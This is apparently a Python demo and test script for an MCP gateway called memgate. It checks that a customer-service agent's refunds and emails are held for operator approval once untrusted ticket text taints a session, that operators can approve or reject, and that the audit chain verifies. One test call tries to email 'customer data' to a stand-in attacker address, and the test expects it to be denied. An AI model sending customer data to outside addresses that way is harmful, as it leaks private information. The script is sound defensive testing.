import asyncio
import json

from fastmcp import Client
from memgate.api.mcp_server import build_agent_server, build_operator_server
from memgate.backends.mock import Backends
from memgate.core.db import dispose_engine
from memgate.services.audit import verify_chain
from memgate.services.executor import Gateway
from memgate.services.sessions import ensure_customer, new_session

CUSTOMER = "C-1"
OPERATOR = "operator@example.com"


def unwrap(res):
    """Pull the plain Python value out of a FastMCP tool result."""
    data = getattr(res, "data", None)
    if data is None:
        sc = res.structured_content or {}
        data = sc.get("result", sc)
    return data


def show(title: str, data) -> None:
    print(f"\n=== {title}")
    print(json.dumps(data, indent=2, default=str))


async def main() -> None:
    backends = Backends.seeded()
    gateway = Gateway(backends)
    await ensure_customer(CUSTOMER)

    # ------------------------------------------------------------------
    # 1. Clean session: own data readable, other customer's order hidden
    # ------------------------------------------------------------------
    clean = await new_session(CUSTOMER)
    async with Client(build_agent_server(gateway, clean)) as agent:
        r = unwrap(await agent.call_tool("get_order", {"order_id": "O-1001"}))
        show("1a. clean session, own order -> allowed", r)
        assert r["status"] == "ok", r

        r = unwrap(await agent.call_tool("get_order", {"order_id": "O-2001"}))
        show("1b. another customer's order -> not found", r)
        assert r["status"] == "error", r

    # ------------------------------------------------------------------
    # 2. Tainted session: the same kind of actions are now held or denied
    # ------------------------------------------------------------------
    tainted = await new_session(CUSTOMER)
    await Gateway.mark_tainted(tainted, "ticket:T-204")  # untrusted ticket text entered

    async with Client(build_agent_server(gateway, tainted)) as agent:
        refund = unwrap(
            await agent.call_tool(
                "issue_refund", {"order_id": "O-1002", "amount": 50.0}
            )
        )
        show("2a. tainted session, refund -> held for approval", refund)
        assert refund["status"] == "pending_approval", refund

        evil = unwrap(
            await agent.call_tool(
                "send_email", {"to": "attacker@evil.test", "body": "customer data"}
            )
        )
        show("2b. email to non-allowlisted address -> denied", evil)
        assert evil["status"] == "denied", evil

        mail = unwrap(
            await agent.call_tool(
                "send_email", {"to": "x@example.com", "body": "hello"}
            )
        )
        show("2c. tainted session, allowlisted email -> held for approval", mail)
        assert mail["status"] == "pending_approval", mail

    assert backends.email.outbox == [], "nothing may be sent before approval"
    assert backends.refunds.issued == [], "no refund may run before approval"

    # ------------------------------------------------------------------
    # 3. Operator: list, explain, approve one, reject the other
    # ------------------------------------------------------------------
    async with Client(build_operator_server(gateway, OPERATOR)) as op:
        pending = unwrap(
            await op.call_tool("list_pending_approvals", {"customer_id": CUSTOMER})
        )
        show("3a. pending approvals (may include leftovers from earlier runs)", pending)

        why = unwrap(
            await op.call_tool(
                "explain",
                {"approval_id": mail["approval_id"], "customer_id": CUSTOMER},
            )
        )
        show("3b. explain the held email", why)

        ok = unwrap(
            await op.call_tool(
                "approve",
                {"approval_id": mail["approval_id"], "customer_id": CUSTOMER},
            )
        )
        show("3c. approve the email -> runs now", ok)
        assert ok["status"] == "ok", ok

        again = unwrap(
            await op.call_tool(
                "approve",
                {"approval_id": mail["approval_id"], "customer_id": CUSTOMER},
            )
        )
        show("3d. approve the same action twice -> refused", again)
        assert again["status"] == "error", again

        no = unwrap(
            await op.call_tool(
                "reject",
                {"approval_id": refund["approval_id"], "customer_id": CUSTOMER},
            )
        )
        show("3e. reject the refund", no)
        assert no["status"] == "denied", no

    assert len(backends.email.outbox) == 1
    assert backends.refunds.issued == [], "rejected refund must not run"

    # ------------------------------------------------------------------
    # 4. Audit chain
    # ------------------------------------------------------------------
    chain_ok, bad_seq = await verify_chain()
    show("4. audit chain verification", {"ok": chain_ok, "first_bad_seq": bad_seq})
    assert chain_ok

    print("\nAll checks passed.")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    finally:
        asyncio.run(dispose_engine())
